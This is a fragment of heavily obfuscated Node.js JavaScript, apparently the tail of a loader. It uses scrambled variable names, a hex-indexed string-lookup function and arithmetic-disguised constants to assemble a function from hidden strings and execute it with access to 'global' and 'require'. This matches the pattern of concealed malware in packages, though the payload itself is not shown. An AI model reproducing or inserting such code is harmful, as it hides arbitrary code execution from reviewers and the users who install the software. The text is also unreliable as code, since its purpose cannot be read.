whI$HYhYohOcpJxH=peel(LviozqWUdhwBLxpTKHqcDZD[Xp_mfwVYitP(0x100)]),LNhqd_kfvBQHZWyBtz$hdAT=peel[whI$HYhYohOcpJxH[Xp_mfwVYitP(0x105)](-parseInt(0xbb8)+Number(0xe9f)+-0x2e7,-parseInt(0x1)*parseInt(parseInt(0x20f6))+-parseInt(0x19cd)+0x1d67*parseInt(0x2))],SnmhDZgoGxyn_CHjI$uCuf=LviozqWUdhwBLxpTKHqcDZD[Xp_mfwVYitP(0xfa)](LNhqd_kfvBQHZWyBtz$hdAT,'',LviozqWUdhwBLxpTKHqcDZD[Xp_mfwVYitP(0xfb)](peel,LviozqWUdhwBLxpTKHqcDZD[Xp_mfwVYitP(0xee)]));LNhqd_kfvBQHZWyBtz$hdAT('',LviozqWUdhwBLxpTKHqcDZD[Xp_mfwVYitP(0xfb)](SnmhDZgoGxyn_CHjI$uCuf,peel(Xp_mfwVYitP(0xf1))))(Math.max(-0x242f,-parseInt(0x242f))+parseInt(0x404)*parseInt(-parseInt(0x5))+parseInt(0x842)*parseInt(0x8));}(global,require);
